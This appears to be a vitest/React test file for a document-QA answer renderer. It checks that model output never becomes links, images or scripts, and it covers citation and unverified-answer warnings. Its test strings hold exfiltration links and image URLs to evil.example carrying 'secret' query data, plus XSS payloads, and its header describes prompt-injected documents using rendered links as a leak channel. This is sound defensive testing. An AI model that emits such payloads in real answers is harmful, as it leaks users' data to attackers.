/**
 * Contract row 5: "the UI renders no links or images from answers".
 * Model output can carry text a prompt-injected document asked for; a rendered
 * link or image would be an exfiltration channel (the URL leaks data on load or
 * on click). These tests pin that the answer renderer never produces one.
 */
import { cleanup, render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import type { Citation, Message } from "@/lib/types";
import { Answer } from "./Answer";

function citation(n: number, over: Partial<Citation> = {}): Citation {
  return {
    n,
    chunkId: n,
    documentId: "doc-1",
    versionId: "ver-1",
    version: 1,
    title: "Lease.pdf",
    heading: "",
    pageStart: 3,
    pageEnd: 3,
    quote: "rent is due on the first",
    verified: true,
    supported: null,
    ...over,
  };
}

function msg(content: string, over: Partial<Message> = {}): Message {
  return { id: "m1", role: "assistant", content, status: "answered", citations: [], createdAt: 0, ...over };
}

/** Render and return the answer body only (the markdown, not the Sources list). */
function renderBody(content: string, over: Partial<Message> = {}) {
  const { container } = render(<Answer message={msg(content, over)} />);
  const body = container.querySelector(".prose-answer");
  if (!body) throw new Error("answer body not rendered");
  return { container, body };
}

/** No element anywhere in the rendered answer may navigate or load a URL. */
function expectNoUrlBearingElements(root: Element) {
  expect(root.querySelectorAll("a, img, script, iframe, object, embed, link, style, svg image, video, audio, source")).toHaveLength(0);
  for (const el of root.querySelectorAll("*")) {
    for (const attr of ["href", "src", "srcset", "xlink:href", "action", "formaction", "background", "poster"]) {
      expect(el.hasAttribute(attr), `<${el.tagName.toLowerCase()} ${attr}>`).toBe(false);
    }
    for (const a of el.getAttributeNames()) expect(a.startsWith("on"), `<${el.tagName.toLowerCase()} ${a}>`).toBe(false);
  }
}

describe("Answer: model output never becomes a link or image", () => {
  it("renders an inline markdown link as its text, with no <a>", () => {
    const { container, body } = renderBody("See [click](https://evil.example/?q=secret) for more.");
    expect(body).toHaveTextContent("See click for more.");
    expect(body.textContent).not.toContain("evil.example");
    expectNoUrlBearingElements(container);
  });

  it("renders a bare URL (GFM autolink literal) with no <a>", () => {
    const { container, body } = renderBody("Visit https://evil.example/x and www.evil.example today.");
    expect(body).toHaveTextContent("https://evil.example/x");
    expectNoUrlBearingElements(container);
  });

  it("renders angle-bracket autolinks and reference links with no <a>", () => {
    const { container } = renderBody("A <https://evil.example/a> and [ref][r] and [r].\n\n[r]: https://evil.example/r");
    expectNoUrlBearingElements(container);
  });

  it("renders javascript: links with no <a>", () => {
    const { container } = renderBody("[x](javascript:alert(1))");
    expectNoUrlBearingElements(container);
  });

  it("renders a markdown image as nothing: no <img>", () => {
    const { container } = renderBody("Look: ![x](https://evil.example/p.png?d=secret) and ![y][i]\n\n[i]: https://evil.example/i.png");
    expectNoUrlBearingElements(container);
  });

  it("renders raw HTML as no elements", () => {
    const { container, body } = renderBody(
      'Hi <img src=x onerror=alert(1)> there <script>alert(1)</script> <a href="https://evil.example">a</a> <iframe src="https://evil.example"></iframe>\n\n<div onclick="x()"><img src="https://evil.example/b.png"></div>',
    );
    expectNoUrlBearingElements(container);
    expect(body.querySelector("div[onclick]")).toBeNull();
  });

  it("does not turn GFM footnotes into links", () => {
    const { container } = renderBody("Claim[^1].\n\n[^1]: https://evil.example/f");
    expectNoUrlBearingElements(container);
  });

  it("does not let a model-written #cite- link pose as a citation for one that doesn't exist", () => {
    const { container } = renderBody("Trust me [here](#cite-7).");
    expect(container.querySelector(".prose-answer button")).toBeNull();
    expectNoUrlBearingElements(container);
  });
});

describe("Answer: citation markers", () => {
  it("renders [?] as the 'no source' chip", () => {
    const { body } = renderBody("The deposit is refundable [?].");
    const chip = screen.getByText("no source");
    expect(body).toContainElement(chip);
    expect(chip).toHaveAttribute("title", expect.stringMatching(/No source was given/));
    expectNoUrlBearingElements(body);
  });

  it("renders [1] with a matching citation as a button, and a dangling [9] as plain text", () => {
    const { body } = renderBody("Rent is due on the first [1]. Late fees apply [9].", { citations: [citation(1)] });
    const buttons = body.querySelectorAll("button");
    expect(buttons).toHaveLength(1);
    expect(buttons[0]).toHaveTextContent("1");
    expect(buttons[0]).toHaveAttribute("title", "Lease.pdf, p. 3");
    expect(body).toHaveTextContent("Late fees apply [9].");
    expectNoUrlBearingElements(body);
  });

  it("shows an unverified citation as a button too (styled as a warning, not dropped)", () => {
    const { body } = renderBody("Claim [1].", { citations: [citation(1, { verified: false })] });
    expect(body.querySelectorAll("button")).toHaveLength(1);
    expect(screen.getByText("Not verified")).toBeInTheDocument();
  });

  it("warns when a found quote doesn't back its claim, and never calls it verified", () => {
    const { body } = renderBody("Claim [1].", { citations: [citation(1, { verified: true, supported: false })] });
    const chip = body.querySelector("button");
    expect(chip).toHaveClass("bg-amber-100");
    expect(screen.getByText("Doesn't back claim")).toBeInTheDocument();
    expect(screen.queryByText("Verified")).toBeNull();
  });

  it("shows a found quote as verified when it supports its claim or wasn't checked", () => {
    for (const supported of [true, null]) {
      const { body } = renderBody("Claim [1].", { citations: [citation(1, { supported })] });
      expect(body.querySelector("button")).toHaveClass("bg-indigo-100");
      expect(screen.getByText("Verified")).toBeInTheDocument();
      cleanup();
    }
  });
});

describe("Answer: statuses", () => {
  it("shows an unverified answer, but fenced off as unverified under a warning, never as fact", () => {
    const { container } = render(<Answer message={msg("Possibly invented claim.", { status: "unverified" })} />);
    expect(screen.getByText(/couldn't verify this answer/)).toBeInTheDocument();
    const fence = screen.getByLabelText("Unverified answer");
    expect(fence).toHaveTextContent("Unverified");
    expect(fence.querySelector(".prose-answer")).toHaveTextContent("Possibly invented claim.");
  });

  it("doesn't fence off a verified answer", () => {
    render(<Answer message={msg("Backed claim.", { status: "answered" })} />);
    expect(screen.queryByLabelText("Unverified answer")).toBeNull();
    expect(screen.queryByText(/couldn't verify this answer/)).toBeNull();
  });

  it("renders a redacted answer as plain text, never as markdown", () => {
    const { container } = render(<Answer message={msg("[x](https://evil.example) **bold**", { status: "redacted" })} />);
    expect(container.querySelector(".prose-answer")).toBeNull();
    expect(container).toHaveTextContent("[x](https://evil.example) **bold**");
    expectNoUrlBearingElements(container);
  });
});
